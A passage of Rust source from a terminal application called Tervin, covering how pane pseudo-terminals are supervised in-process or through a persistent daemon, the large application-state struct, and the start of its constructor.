        .map(|(id, session)| (id.to_string(), session.child_process()))
        .collect()
}

impl Terminals {
    /// Panes owned by this process, and the reason that is who owns them.
    pub fn in_process(reason: impl Into<String>) -> Self {
        Self::InProcess {
            registry: TerminalRegistry::new(),
            reason: reason.into(),
            notice: None,
            socket: None,
        }
    }

    /// Panes owned by this process because the supervisor on `socket` could not be had, which
    /// is said once at startup and stays in Settings.
    pub fn fallen_back(socket: &Path, why: String) -> Self {
        Self::InProcess {
            registry: TerminalRegistry::new(),
            notice: Some(why.clone()),
            reason: why,
            socket: Some(socket.to_path_buf()),
        }
    }

    /// Panes owned by the supervisor `client` is connected to.
    pub fn over(socket: &Path, client: Arc<DaemonClient>) -> Self {
        Self::Daemon(DaemonSupervisor {
            socket: socket.to_path_buf(),
            client: RwLock::new(client),
            watcher: RwLock::new(None),
            restart: None,
            keeps_new: true,
            reconnecting: Mutex::new(()),
            here: TerminalRegistry::new(),
        })
    }

    /// Hold new panes in this process, and go on showing what a supervisor already has.
    pub fn keeping_no_more(mut self) -> Self {
        if let Self::Daemon(daemon) = &mut self {
            daemon.keeps_new = false;
        }
        self
    }

    /// Let a new pane start a supervisor again with `exe`, should this one end.
    pub fn restarted_with(mut self, exe: &Path) -> Self {
        if let Self::Daemon(daemon) = &mut self {
            daemon.restart = Some(exe.to_path_buf());
        }
        self
    }

    /// The socket to ask what is kept running, or `None` where none was ever looked for.
    pub fn kept_socket(&self) -> Option<PathBuf> {
        match self {
            Self::Daemon(daemon) => Some(daemon.socket.clone()),
            Self::InProcess { socket, .. } => socket.clone(),
        }
    }

    /// Whether this pane goes on when this process ends.
    pub fn keeps(&self, pane_id: &PaneId) -> bool {
        match self {
            Self::Daemon(daemon) => daemon.here.get(pane_id).is_none(),
            Self::InProcess { .. } => false,
        }
    }

    /// The daemon listening on `socket`, or this process and the reason it is not that.
    ///
    /// Nothing here starts a daemon: that is [`crate::kept::open`], which a launch goes
    /// through unless the person switched it off (#992).
    pub fn connect(socket: &Path) -> Self {
        match DaemonClient::connect(socket) {
            Ok(client) => Self::over(socket, client),
            // Two wordings, because they are two different situations and the fallback
            // reads identically otherwise. Nothing listening is the ordinary case and
            // deserves no alarm; a daemon that answered and could not be used is the
            // version-skew case, whose own sentence names both versions and what stopping
            // it would cost — so it is quoted rather than summarised.
            Err(ClientError::Connect { source, .. }) => Self::InProcess {
                registry: TerminalRegistry::new(),
                reason: format!(
                    "No daemon is listening on {} ({source}); panes end when this window does.",
                    socket.display()
                ),
                notice: None,
                socket: Some(socket.to_path_buf()),
            },
            Err(err) => {
                // Said at startup as well as in Settings. A daemon that answered is holding
                // processes for the person, and one Tervin declines to use is a surprise they
                // would otherwise find out about by losing a build on quit.
                Self::fallen_back(
                    socket,
                    format!(
                        "The daemon on {} could not be used: {err}. Panes end when this window \
                         does.",
                        socket.display()
                    ),
                )
            }
        }
    }

    /// What to put on the rail at startup about this choice, if anything.
    pub fn startup_notice(&self) -> Option<String> {
        match self {
            Self::InProcess { notice, .. } => notice.clone(),
            Self::Daemon(_) => None,
        }
    }

    /// The programs of the panes that end with this process.
    pub fn children_here(&self) -> Vec<crate::peer::PaneChild> {
        match self {
            Self::InProcess { registry, .. } => children_of(registry),
            Self::Daemon(daemon) => children_of(&daemon.here),
        }
    }

    /// Every live pane's child as it was recorded at spawn, or `None` where it could not be read:
    /// what the control socket's access check walks a caller's parent chain to.
    ///
    /// A daemon is asked on a connection of its own, so a slow answer that ends that connection
    /// leaves the one carrying the panes' bytes alone.
    pub fn pane_children(&self) -> Result<Vec<crate::peer::PaneChild>, String> {
        match self {
            Self::InProcess { registry, .. } => Ok(children_of(registry)),
            Self::Daemon(daemon) => {
                let here = children_of(&daemon.here);
                let listed = DaemonClient::connect(&daemon.socket).and_then(|client| client.list());
                match listed {
                    Ok(panes) => Ok(panes
                        .into_iter()
                        .filter(|pane| pane.alive)
                        .map(|pane| (pane.pane_id.to_string(), pane.child))
                        .chain(here)
                        .collect()),
                    // This window's own are known whether or not the daemon answers.
                    Err(_) if !here.is_empty() => Ok(here),
                    Err(e) => Err(format!("Tervin's daemon did not list its panes: {e}")),
                }
            }
        }
    }

    /// The process `pane` was started with, whoever holds the pane. It asks the daemon.
    pub fn pane_child(&self, pane: &PaneId) -> Option<terminal_core::process::ChildProcess> {
        let panes = self.pane_children().ok()?;
        panes.into_iter().find(|(id, _)| id == pane.as_str())?.1
    }

    /// Be told whenever this window loses its connection to the daemon.
    ///
    /// A no-op for the in-process arm, and not because it is unimplemented there: a
    /// window that owns its own pseudo-terminals has no connection to lose, and the
    /// only way its panes end is the one every pane has had since before any of this —
    /// their child exits, and `PtyEvent::Exited` says so.
    pub fn watch_disconnect(&self, notify: DisconnectWatcher) {
        if let Self::Daemon(daemon) = self {
            daemon.watch(notify);
        }
    }

    /// Open a pane this process holds whatever is in force, so it ends with the window.
    pub fn spawn_here(
        &self,
        config: PtyConfig,
        sink: Arc<dyn Fn(PtyEvent) + Send + Sync>,
    ) -> Result<(), TerminalError> {
        match self {
            Self::InProcess { registry, .. } => registry.spawn(config, sink)?,
            Self::Daemon(daemon) => daemon.here.spawn(config, sink)?,
        };
        Ok(())
    }

    /// Open a pane and route its events to `sink`.
    ///
    /// What comes back is a line to say, when the pane was meant to outlive this window and
    /// will not.
    pub fn spawn(
        &self,
        mut config: PtyConfig,
        sink: Arc<dyn Fn(PtyEvent) + Send + Sync>,
    ) -> Result<Option<String>, TerminalError> {
        match self {
            Self::InProcess { registry, .. } => {
                registry.spawn(config, sink)?;
                Ok(None)
            }
            Self::Daemon(daemon) if !daemon.keeps_new => {
                daemon.here.spawn(config, sink)?;
                Ok(None)
            }
            Self::Daemon(daemon) => {
                // A daemon that went away must not cost this window every pane it opens
                // afterwards, so a new pane is what makes it look for one again.
                let client = match (daemon.reconnected(), &daemon.restart) {
                    (Ok(client), _) => client,
                    (Err(gone), None) => return Err(gone.into()),
                    (Err(gone), Some(exe)) => match daemon.restarted(gone, exe) {
                        Ok(client) => client,
                        Err(why) => {
                            daemon.here.spawn(config, sink)?;
                            return Ok(Some(format!(
                                "New terminals end when Tervin quits, because the process that \
                                 keeps them running could not be started again: {why}"
                            )));
                        }
                    },
                };

                // The app's environment, stated rather than inherited.
                //
                // `CommandBuilder::new` snapshots the environment of whichever process
                // calls it, and that process is now the daemon — which was started by
                // some earlier login and outlives this one. Left alone, a pane opened
                // today would get the `PATH`, the `SSH_AUTH_SOCK` and the virtualenv of
                // whatever started the daemon a week ago, and it would do it silently.
                //
                // The pane's own pairs go on last so a caller that set one still wins.
                //
                // `PtyConfig::env` adds to what the daemon has and cannot take away, which is
                // why a daemon is started with next to nothing (`kept::OWN_ENVIRONMENT`). A
                // value that is not UTF-8 is the one thing a pane loses by it.
                let mut env = app_environment();
                env.append(&mut config.env);
                config.env = env;
                client.spawn(config, sink)?;
                Ok(None)
            }
        }
    }

    /// Take over a pane a previous Tervin process opened.
    ///
    /// The one call that has no in-process answer, and that is the whole shape of what
    /// a daemon buys: a window that owns its own pseudo-terminals has nothing left from
    /// the window before it, so the in-process arm refuses and says which supervisor is
    /// in force. Nothing here starts a daemon to make the refusal go away — see
    /// [`Terminals::connect`].
    ///
    /// `size` is the columns and rows this window draws the pane at, which the replay is
    /// laid out for. `boundary` is told where the replay stopped and the live stream started. It runs
    /// on the client's reader thread between two chunks, which is the only position the
    /// distinction is exact from; see `terminal_core::daemon::client`.
    ///
    /// This is also the call a pane makes after its supervisor went away, which is why
    /// it looks for a daemon again rather than refusing on the connection it has. The
    /// three answers it can come back with are all worth having and all different: the
    /// session is still there and this window now has it; a daemon is listening and has
    /// never heard of the pane, so it is gone; or nothing is listening at all.
    pub fn attach(
        &self,
        pane_id: &PaneId,
        size: Option<(u16, u16)>,
        sink: Arc<dyn Fn(PtyEvent) + Send + Sync>,
        boundary: Box<dyn FnOnce(Replay) + Send>,
    ) -> Result<PaneStatus, TerminalError> {
        match self {
            Self::InProcess { reason, .. } => Err(TerminalError::NothingToAttachTo(format!(
                "pane {pane_id} was not opened by a process that is still running. {reason}"
            ))),
            Self::Daemon(daemon) => Ok(daemon
                .reconnected()?
                .attach(pane_id, size, sink, boundary)?),
        }
    }

    pub fn write(&self, pane_id: &PaneId, data: &[u8]) -> Result<(), TerminalError> {
        match self {
            Self::InProcess { registry, .. } => Ok(registry.write(pane_id, data)?),
            // The connection as it stands, never a fresh one. These name a pane the
            // *held* connection opened, and a daemon that has just been connected to
            // has never heard of it — so a reconnect here would turn "this window lost
            // sight of your pane" into "no such pane", which is a stronger claim than
            // anything was observed.
            Self::Daemon(daemon) if daemon.here.get(pane_id).is_some() => {
                Ok(daemon.here.write(pane_id, data)?)
            }
            Self::Daemon(daemon) => Ok(daemon.current().write(pane_id, data)?),
        }
    }

    pub fn resize(&self, pane_id: &PaneId, cols: u16, rows: u16) -> Result<(), TerminalError> {
        match self {
            Self::InProcess { registry, .. } => Ok(registry.resize(pane_id, cols, rows)?),
            Self::Daemon(daemon) if daemon.here.get(pane_id).is_some() => {
                Ok(daemon.here.resize(pane_id, cols, rows)?)
            }
            Self::Daemon(daemon) => Ok(daemon.current().resize(pane_id, cols, rows)?),
        }
    }

    /// Have a pane's program wait for its window, or go on. False where it cannot be asked to:
    /// a supervisor from before it could be, or a pane that is not open.
    pub fn hold(&self, pane_id: &PaneId, on: bool) -> bool {
        // This window is the only one there is to hold a pane of this process's own.
        const WINDOW: u64 = 0;
        match self {
            Self::InProcess { registry, .. } => registry.hold(pane_id, WINDOW, on),
            Self::Daemon(daemon) => {
                daemon.here.hold(pane_id, WINDOW, on) || daemon.current().hold(pane_id, on)
            }
        }
    }

    pub fn close(&self, pane_id: &PaneId) -> Result<(), TerminalError> {
        match self {
            Self::InProcess { registry, .. } => Ok(registry.close(pane_id)?),
            Self::Daemon(daemon) if daemon.here.get(pane_id).is_some() => {
                Ok(daemon.here.close(pane_id)?)
            }
            Self::Daemon(daemon) => Ok(daemon.current().close(pane_id)?),
        }
    }

    /// Ask the daemon now, rather than report what answered at launch (spec 016 E7).
    pub fn daemon_status(&self) -> DaemonStatus {
        match self {
            Self::InProcess { reason, .. } => DaemonStatus::NoDaemon {
                reason: reason.clone(),
            },
            Self::Daemon(daemon) => probe_daemon(&daemon.socket, DAEMON_PROBE_PATIENCE),
        }
    }

    /// Which supervisor is in force, as the Environment surface reports it.
    pub fn status(&self) -> SupervisorStatus {
        match self {
            Self::Daemon(daemon) => SupervisorStatus {
                kind: SupervisorKind::Daemon,
                socket: Some(daemon.socket.display().to_string()),
                reason: None,
                // Read rather than remembered, so this row cannot go on describing a
                // connection that has since ended.
                lost: daemon.current().connection_ended(),
            },
            Self::InProcess { reason, .. } => SupervisorStatus {
                kind: SupervisorKind::Window,
                socket: None,
                reason: Some(reason.clone()),
                lost: None,
            },
        }
    }
}

/// Everything the application owns.
pub struct AppState {
    /// Who owns the pseudo-terminals behind this session's panes.
    ///
    /// Not an `Arc<TerminalRegistry>` any more, and the difference is the point: the
    /// registry may not be here at all. See [`Terminals`].
    pub terminals: Terminals,
    pub panes: RwLock<HashMap<PaneId, PaneState>>,
    /// What records the panes of the person's own tmux: see [`crate::tmux_cc::cards::Recording`]
    /// for why they are not among [`Self::panes`].
    pub tmux_panes: RwLock<HashMap<PaneId, crate::tmux_cc::cards::Recording>>,
    /// Panes reading input they do not echo — a `sudo` prompt, `ssh`, `read -s`.
    ///
    /// Reported by the pty's own termios watcher; see `terminal_core::PtyEvent`. A set
    /// of the panes holding one rather than a flag on [`PaneState`], because the
    /// question is asked by callers that have no pane record to hand — a scrollback
    /// write names a pane it is about to persist the screen of — and because the answer
    /// for a pane not in it is the same as for a pane that has never existed.
    ///
    /// Not part of [`PaneState`] for one more reason worth stating: this outlives
    /// nothing. It is cleared when the pane exits, and a pane that has gone is reading
    /// nothing.
    ///
    /// With when it began, which is what tells one question from the next in the same pane.
    secure_input: RwLock<HashMap<PaneId, Instant>>,
    /// See [`AppState::pane_order`].
    pane_order: Mutex<()>,
    /// When each pane last had a program's notification raised as a banner.
    ///
    /// Read and written only by `commands::notify_program`, under one lock, so the
    /// ten-second rule in `macos::notify::program::QUIET_FOR` holds per pane. Not
    /// cleared when a pane closes: one entry per pane that ever raised a banner in this
    /// process is the whole of what it can grow to.
    pub program_banners: Mutex<HashMap<PaneId, Instant>>,
    /// Where each open pane sits, for the first line of a program's banner (#151).
    ///
    /// Each window's whole list, keyed by its label and replaced whole by
    /// `commands::pane_places`, and not a field
    /// of [`PaneState`]: an attach replaces that record, and a place is the window's fact
    /// about its own layout, whichever path the pane's session arrived by.
    pub pane_places: Mutex<HashMap<String, Vec<crate::macos::notify::program::Place>>>,
    /// Workspace windows the person closed in this run (#330). Their webview's last save
    /// is dropped, so a closed window is not offered again at the next launch.
    pub closed_windows: Mutex<HashSet<String>>,
    /// What a window that is being built is to open in place of its saved session (#982), by its
    /// label: taken once by that window, so a reload restores what it holds by then.
    pub window_openings: Mutex<HashMap<String, String>>,
    /// The pane keys each workspace window last asked `scrollback_retain` to keep (#330).
    /// Saved output is kept for the union, so one window's save cannot delete another's.
    pub retained_scrollback: Mutex<HashMap<String, Vec<String>>>,
    /// Spec 050: each pane's latest program notification, for the menu bar extra.
    ///
    /// Written by `macos::menu_bar::note_program_notification`, emptied by the menu's
    /// Mark Read, and pruned to the open panes whenever the menu is built.
    pub program_notices: Mutex<HashMap<PaneId, crate::macos::menu_bar::ProgramNotice>>,
    /// Spec 050: the idle-sleep assertion, while Keep Mac Awake holds one.
    pub keep_awake: Mutex<Option<crate::macos::keep_awake::Assertion>>,
    /// Spec 058: what was read from a Git address, until it is installed.
    pub fetched_extensions: crate::extension_git::Held,
    /// The catalogues that were read to be added, until one is.
    pub looked_catalogues: crate::extension_catalogue::Looked,
    /// The `proofmesh mcp` each project's questions go to (#341). Empty until one is asked.
    pub proofmesh: crate::proofmesh::Proofmesh,
    /// `proofmesh watch` for the open project, once the person starts it (#343).
    pub proofmesh_watch: crate::proofmesh_watch::Watch,
    /// The open project's sidecars (spec 041).
    pub sidecars: crate::sidecar::Sidecars,
    /// The file panel's language servers (#989).
    pub language_servers: crate::language_server::Servers,
    /// The programs of the person's extensions (spec 058), which no project change touches.
    pub programs: crate::sidecar::Sidecars,
    /// The previews the person opened from the window, and who is driving each (spec 044).
    pub previews: Arc<crate::drive::Previews>,
    /// The one secret agents may use by a local address and never see (#916).
    pub secret_address: Arc<crate::secret_address::Desk>,
    /// The person's sign-ins to MCP servers (#1018).
    pub mcp_sign_ins: Arc<crate::mcp_sign_in::SignIns>,
    /// The person's own phone, which may refuse and not allow (#929).
    pub phone: Arc<crate::phone::Phone>,
    pub store: Arc<Store>,
    /// The board: Specs, Tasks, Roles, verdicts and gate requests.
    ///
    /// A second database beside `store`, and `tervin_core::paths::board_db` carries the
    /// argument for why the two are not one file. An `Arc` for `completions`' reason: a
    /// command takes a handle and hands it to the blocking pool without carrying the
    /// whole of `AppState` along.
    pub work: Arc<tervin_work::Store>,
    /// Host-owned launch snapshots; only their opaque tickets cross IPC.
    pub launches: crate::work::Launches,
    /// Previewed arenas, each taken once (spec 031).
    pub arenas: crate::work::arena::Arenas,
    /// Serializes verdict effects across awaits without holding the Thread registry.
    pub verdicts: tokio::sync::Mutex<()>,
    /// Owns the cleanup of containers whose removal was not confirmed, and names the
    /// records directory every release path reads (spec 008, A1).
    pub containers: Arc<crate::containers::Reaper>,
    /// The last docker probe and every observation since start, in memory only: a launch
    /// preview reads them and never asks docker itself (spec 008, T019).
    pub isolation: RwLock<crate::work::LaunchIsolation>,
    pub git: GitService,
    /// Project file index, backing `@path` completion and file search.
    pub files: FileIndex,
    /// The project whose index has been asked for and not yet walked, when one has.
    ///
    /// `Some` means a walker thread is on it or about to be; `None` means there is
    /// none, and the next request starts one. That is the whole of the queue —
    /// [`crate::commands::reindex_project`] holds it for the two lines that read and
    /// write it, and never across a walk.
    ///
    /// It exists because opening a project used to spawn a detached walker per call,
    /// which was fine when the only callers were the palette and a `tervin://` link and
    /// is not now that every cross-project `cd` in the focused pane reaches the same
    /// body. Hopping between two repositories started one full-tree walk per hop with
    /// nothing cancelling the last; with a slot, N hops cost at most two walks and the
    /// second is the project the window ended up in.
    pub(crate) index_pending: Mutex<Option<PathBuf>>,
    /// Which run of the project's text search should finish (spec 014).
    pub(crate) indexing_text: crate::knowledge::Indexing,
    pub rules: Arc<RulesEngine>,
    pub agents: RwLock<RuntimeRegistry>,
    /// The discovery the window last asked for, which Model providers draws its endpoints
    /// from without probing them again. Written only by `agents_discovery`.
    pub discovery: crate::providers::DiscoveryCache,
    /// Tervin Rules as a permission arbiter, kept so an adapter registered later
    /// gets the same gate as the ones present at startup.
    arbiter: RwLock<Option<Arc<dyn PermissionArbiter>>>,
    /// The agents blocked on a person right now. See [`Holds`].
    pub holds: Arc<Holds>,
    /// Answers to agents' questions, under way (spec 032 US5).
    pub agent_answers: crate::agent_questions::Answers,
    /// A form answers only the host request that opened it. It grants no permission.
    pub(crate) thread_forms: Arc<ThreadForms>,
    /// What each Thread launched for a Task is held to. See [`LaunchTerms`].
    launch_terms: Arc<RwLock<LaunchTerms>>,
    /// Held while a Task's limit moves between the board and `launch_terms`, so the two
    /// cannot be left saying different things. Never taken on the way to a decision.
    token_limits: Mutex<()>,
    /// Where a permission decision's rows are written. See [`crate::recorder`].
    pub recorder: Arc<Recorder>,
    /// The agent profiles in force.
    ///
    /// Loaded from `agents.toml` at startup, rewritten by Settings, and replaced by
    /// [`crate::config_watch`] when the file changes under a running Tervin — but only
    /// ever by a file that parsed. A failed reload leaves this exactly as it was.
    pub profiles: RwLock<ProfileConfig>,
    /// Set where a save found the file saying something else (#1042), so that the watcher reads it
    /// again though its time and size are the ones it has read.
    pub profiles_again: std::sync::atomic::AtomicBool,
    /// The terminal profiles in force.
    ///
    /// The same arrangement as `profiles` above and for the same reasons — loaded from
    /// `terminals.toml` at startup, rewritten by Settings, replaced by
    /// [`crate::config_watch`] only by a file that parsed — and a different file, because
    /// what a pane runs and which agent account is authenticated have nothing to say to
    /// each other.
    ///
    /// Named in full because `terminals` above is the live PTY registry: one is a set of
    /// saved configurations, the other is the running sessions themselves.
    pub terminal_profiles: RwLock<TerminalProfileConfig>,
    pub threads: RwLock<HashMap<ThreadId, ThreadRuntime>>,
    /// Packets prepared and not yet sent, behind the lock every Thread deletion takes.
    pub handoff_snapshots: crate::handoff_snapshots::HandoffSnapshots,
    /// Worktrees Tervin created for Threads and has not removed.
    ///
    /// Two jobs, and the second is the reason it is a registry rather than a field
    /// on [`ThreadRuntime`]. It says where each Thread's edits go; and it is the
    /// *only* thing that widens the project confinement, so a path outside the open
    /// project is accepted by `git_status` and `fs_list_dir` exactly when Tervin
    /// itself created it. Keyed on what was created rather than on what a path looks
    /// like: `paths::worktrees_dir()` is a directory anyone can name, and "it is
    /// shaped like one of ours" is a check a caller can satisfy by typing.
    ///
    /// An entry outlives its Thread when the worktree does. A Thread that stops with
    /// uncommitted work keeps its checkout, and the reason it was kept — there is
    /// work in there — is also the reason Review must still be able to look at it. After a
    /// restart `commands::held_worktrees` takes it back, on Tervin's own record of it (#851).
    pub worktrees: RwLock<HashMap<ThreadId, ThreadWorktree>>,
    /// The worktree of a Thread still being launched, for the rules alone: an ACP agent can ask
    /// while answering `session/new`, before [`Self::worktrees`] holds it (#625). Confinement
    /// never reads it, so it grants nothing.
    pub placing: RwLock<HashMap<ThreadId, ThreadWorktree>>,
    /// Where a Thread still being launched starts, one with no worktree included, so what it asks
    /// first is held to the circuit-breaker session it starts in (spec 022).
    pub starting: RwLock<HashMap<ThreadId, PathBuf>>,
    /// The hold on each Task whose session was started again and could not be confirmed ended when
    /// that failed. No Thread is registered for it, so this is what keeps the Task from another
    /// agent, here and in every other Tervin, until this one quits (#844).
    pub unseen: Mutex<Vec<crate::work::TaskHold>>,
    /// The files the file panel currently has open, and what is known about each.
    ///
    /// Deliberately narrow, and the narrowness is the decision: see
    /// [`crate::open_files`], which opens with why this is not the file watching the
    /// explorer refuses to do.
    ///
    /// One set for each window, by label: the same file open in two is two baselines, and closing
    /// it in one must not stop the other from hearing of a change.
    pub open_files: Mutex<HashMap<String, Arc<crate::open_files::OpenFiles>>>,
    /// What each window says it holds in files. See [`crate::window_files`].
    pub window_files: crate::window_files::AllFiles,
    /// The pages in panes. See [`crate::page_pane`].
    pub pages: Arc<crate::page_pane::Pages>,
    /// Directory large Block outputs spill to.
    pub spill_dir: PathBuf,
    /// The project the workspace is currently pointed at.
    pub project_root: Mutex<PathBuf>,
    /// Warnings the user should see, surfaced once each in the UI.
    ///
    /// Named for startup because that is where they began, and no longer only from
    /// there: a config file that stops parsing while Tervin runs adds one here too, so
    /// the reason is still available to anyone who opens the panel later rather than
    /// only in the instant the event was emitted.
    pub startup_notices: RwLock<Vec<String>>,
    /// Agents the user started themselves in a pane, which Tervin observes but
    /// cannot drive.
    pub pane_agents: crate::pane_agents::PaneAgents,
    /// Agents in panes paused while nobody uses them (#1006).
    pub agent_pause: crate::agent_pause::AgentPause,
    /// Whether the active theme's background is dark, and which panes asked to be told
    /// when that changes (DEC mode 2031).
    ///
    /// Held here because the answer comes from the UI's theme while the question arrives
    /// on the PTY pump, and the two never meet otherwise.
    pub color_scheme: Mutex<ColorSchemeState>,
    /// Programs asking to read the clipboard (#1025).
    pub clipboard_reads: crate::clipboard_read::Reads,
    /// Commands agents ran, being turned into Blocks.
    pub agent_blocks: crate::agent_blocks::AgentBlocks,
    /// Background work this session: index walks and retention prunes.
    ///
    /// Built before the rest of this struct, because the retention prune runs in
    /// [`AppState::new`] before there is an `AppState` for it to report into — and a
    /// task that had to wait for one would be a task recorded after its work was
    /// over.
    pub tasks: crate::tasks::Tasks,
    /// What the user's shell offers, per prefix, directory and shell.
    ///
    /// `Arc` so a command can take a handle and hand it to the blocking pool without
    /// carrying the whole of `AppState` along.
    pub completions: Arc<CompletionCache>,
    /// The system-wide chord that summons the window, and whether the OS took it.
    ///
    /// Here rather than in the settings table alone because the two answer different
    /// questions: the table holds what the user chose, and this holds what is actually
    /// registered right now. A stored chord that the OS refused is exactly the case
    /// where they differ, and reading the setting to answer "is the hotkey live" would
    /// report a capability from configuration. See [`crate::hotkey`].
    pub hotkey: crate::hotkey::Hotkey,
    /// The chord that drops the quick terminal down, held the same way as [`Self::hotkey`]
    /// and reported separately, so Settings says per chord what the OS did with it.
    pub quick_hotkey: crate::hotkey::Hotkey,
    /// The user's triggers, compiled.
    ///
    /// One `Arc` swapped as a whole rather than a set each pane holds a copy of: a
    /// pane that kept its own copy would keep matching a pattern the user had just
    /// deleted until it happened to be handed a new one, and there would be no single
    /// answer to "what is running". Private, because a set written here without going
    /// through [`AppState::save_triggers`] would be one that is running and nothing
    /// remembers.
    triggers: RwLock<Arc<ActiveTriggers>>,
    /// The open project's own triggers, as `.tervin/triggers.toml` was last read.
    ///
    /// Kept beside the compiled set rather than only inside it because the two sets are
    /// composed on every save: the user editing their own triggers must not delete the
    /// project's, and reading the directory again on a keystroke to find out what they
    /// were would be a directory walk per save.
    ///
    /// Re-read by [`AppState::reload_project_triggers`], which is called when the
    /// project changes and when its `.tervin/` is answered about — not on a watch. A
    /// `triggers.toml` edited under a running Tervin therefore keeps matching as it was
    /// until one of those happens; what it cannot do is *run* anything, because the
    /// edit changes the directory's fingerprint and [`AppState::project_consent`] reads
    /// that fresh.
    project_triggers: RwLock<Arc<Vec<Trigger>>>,
    /// Held from the read to the swap by whatever puts a set in force, so a save and a
    /// project reload take turns: one that published what it read before the other's
    /// write would bring back a trigger just deleted (#474).
    trigger_change: Mutex<()>,
    /// The user's own set in force, and the revision of the stored value it was read from,
    /// so another process's save is followed here and a reload that cannot read the store
    /// keeps what is running (#494). Changed only with `trigger_change` held.
    global_triggers: Mutex<(String, Arc<Vec<Trigger>>)>,
    /// The last answer [`AppState::project_consent`] read, and when.
    ///
    /// See that method for why an answer that costs a directory walk is reused at all.
    project_consent: Mutex<Option<(Instant, Consent)>>,
    /// Every trigger match that asked to run a command or start a Thread, by the number
    /// `trigger://fired` carried, so the write or the launch can ask whether it still may
    /// (#470, #471, #491). Equal ones are kept once, so this grows with the definitions
    /// and answers seen, not with the matches.
    matches: RwLock<Vec<MatchedTrigger>>,
    /// When each trigger acted in the last minute, and the ones the loop guard has turned
    /// off in this process. See [`AppState::guard_dispatch`].
    loop_guard: Mutex<HashMap<GuardKey, GuardCount>>,
    /// How many answers this process has given about each project's `.tervin/`, by
    /// [`consent_key`]. A match notes the count before it reads the answer, and a write
    /// for it is refused once the count has moved: a withdrawal then stops what waits.
    consent_answers: Mutex<HashMap<String, u64>>,
    /// Trigger matches waiting for the Block they happened in to be written.
    ///
    /// Here rather than beside the builder that produced them, because the two ends of
    /// this are in different places: a match arrives while a command is running and the
    /// Block it anchors to only reaches the database when that command ends. See
    /// [`crate::trigger_capture`].
    pub captures: crate::trigger_capture::PendingCaptures,
    /// Unattended dispatches waiting for the Blocks they become, so the ledger can name
    /// who asked instead of filing a trigger and a control-socket submit as the user.
    ///
    /// Beside `captures` and for the same reason: the two ends are in different places,
    /// since the dispatch happens while nothing is in the database and the Block reaches
    /// it when the command ends. An `Arc` because [`crate::ctl::CtlDeps`] holds the same
    /// queue — one dispatcher writes into it and one reader spends it, and a second queue
    /// would be a second answer to "who ran this". See [`crate::origin`].
    pub origins: Arc<crate::origin::PendingOrigins>,
    /// Blocks seen starting and finishing, without their output, so `ctl` can answer about a
    /// Block before its row is written. See [`crate::block_watch`].
    pub blocks: Arc<crate::block_watch::BlockWatch>,
    /// What each Thread was last seen doing, for `ctl wait-thread` (#923).
    pub thread_watch: Arc<crate::thread_watch::ThreadWatch>,
    /// The screens the person attached for `tervin ctl read-screen`, one read each.
    pub screens: Arc<crate::ctl::screen::Screens>,
    /// The panes scripts made with `tervin ctl split-pane`, for the most one may have.
    pub ctl_splits: Arc<crate::ctl::splits::Splits>,
    /// Messages one agent wrote for another, waiting for the person's Send (#1034).
    pub letters: Arc<crate::letters::Letters>,
    /// The Thread the person let see every agent, if there is one (#1034).
    pub assistant: Arc<crate::assistant::Assistant>,
    /// Live tmux control-mode connections, and the map from the pane ids they minted
    /// to the tmux panes behind them. [`AppState::pane_write`] and its siblings ask
    /// here before the PTY registry, which is what lets a control-mode pane share the
    /// UI's ordinary write path. See [`crate::tmux_cc`].
    pub tmux_cc: crate::tmux_cc::TmuxCc,
    /// Which window each pane's output goes to, and the panes on their way to another (#980).
    pub moves: crate::pane_move::Moves,
    /// The panes whose shell is being given a line the person wrote in a text field (#1032).
    pub giving: crate::ctl::command_line::Giving,
    /// The external control socket's listener, while one is running.
    ///
    /// `None` is the shipped default and the whole of the off state: no listener, no
    /// socket file, nothing for another process to connect to. Held here rather than
    /// derived from the stored setting because the two can differ — a bind that
    /// failed, a toggle mid-session — and "is the socket live" has to be answered
    /// from what is actually running. See [`crate::ctl`].
    pub ctl: Mutex<Option<crate::ctl::CtlServer>>,
    /// The agents that go on when this window closes. See [`crate::holds`].
    pub held: crate::holds::Held,
}

/// Refuse to start over a database a newer Tervin wrote, having written nothing: each file
/// is asked without being opened for writing (spec 046, US4).
pub fn refuse_newer_databases() -> anyhow::Result<()> {
    Store::refuse_if_newer(&tervin_core::paths::workspace_db())?;
    tervin_work::Store::refuse_if_newer(&tervin_core::paths::board_db())?;
    Ok(())
}

impl AppState {
    /// Build application state with the panes owned by this process.
    ///
    /// In-process on purpose, and not as a fallback: a constructor that went looking for
    /// a daemon would start one behind every test that builds state, and a daemon is by
    /// definition a process that outlives its caller. Choosing the other arm is
    /// [`AppState::with_terminals`], and [`crate::run`] is the one caller that does.
    pub fn new() -> anyhow::Result<Arc<Self>> {
        Self::with_terminals(Terminals::in_process(NO_DAEMON_ASKED_FOR))
    }

    /// Build application state, opening the local database, with a chosen supervisor.
    pub fn with_terminals(terminals: Terminals) -> anyhow::Result<Arc<Self>> {
        Self::open(move |_| terminals)
    }

    /// The same, with the supervisor chosen once the settings can be read.
    pub fn open(terminals: impl FnOnce(&Store) -> Terminals) -> anyhow::Result<Arc<Self>> {
        Self::build(terminals, None)
    }

    /// What one launch in `project` needs, for `tervin agent start` (#1034): the rules, profiles,
    /// adapters and stores of an opened Tervin, and none of what opening one does. Nothing is
    /// migrated, pruned, indexed, settled, swept or followed, and no file is written to be edited:
    /// all of that is the app's, which may be starting at this moment.
    pub fn for_one_launch(project: PathBuf) -> anyhow::Result<Arc<Self>> {
        let terminals = Terminals::in_process(NO_DAEMON_ASKED_FOR);
        Self::build(move |_| terminals, Some(project))
    }

    fn build(
        terminals: impl FnOnce(&Store) -> Terminals,
        one_launch: Option<PathBuf>,
    ) -> anyhow::Result<Arc<Self>> {
        let opens = one_launch.is_none();
        // Before either store is opened and before any directory is made, so a refusal of
        // one writes nothing beside it (spec 046, T012). Each `open` below asks again,
        // under its write lock.
        refuse_newer_databases()?;
        tervin_core::paths::ensure_dirs()?;

        // Asked before `open` makes it: with a database there, somebody has used Tervin here, and
        // the window asks them before it changes how their Tervin looks (#968).
        let first_run = tervin_core::paths::workspace_db()
            .symlink_metadata()
            .is_err();
        let workspace = tervin_core::paths::workspace_db();
        let store = Arc::new(match opens {
            true => Store::open(&workspace)?,
            false => Store::open_current(&workspace)?,
        });
        if opens {
            if let Err(e) = store.kv_set(FIRST_RUN_KEY, if first_run { "true" } else { "false" }) {
                tracing::warn!("whether this is a first launch was not stored: {e}");
            }
        }
        // Opened here rather than lazily on the first Spec command, because the
        // migration is what `open` does and a migration that ran on a keystroke would
        // happen while somebody was waiting for a list.
        let board = tervin_core::paths::board_db();
        let work = Arc::new(match opens {
            true => tervin_work::Store::open(&board)?,
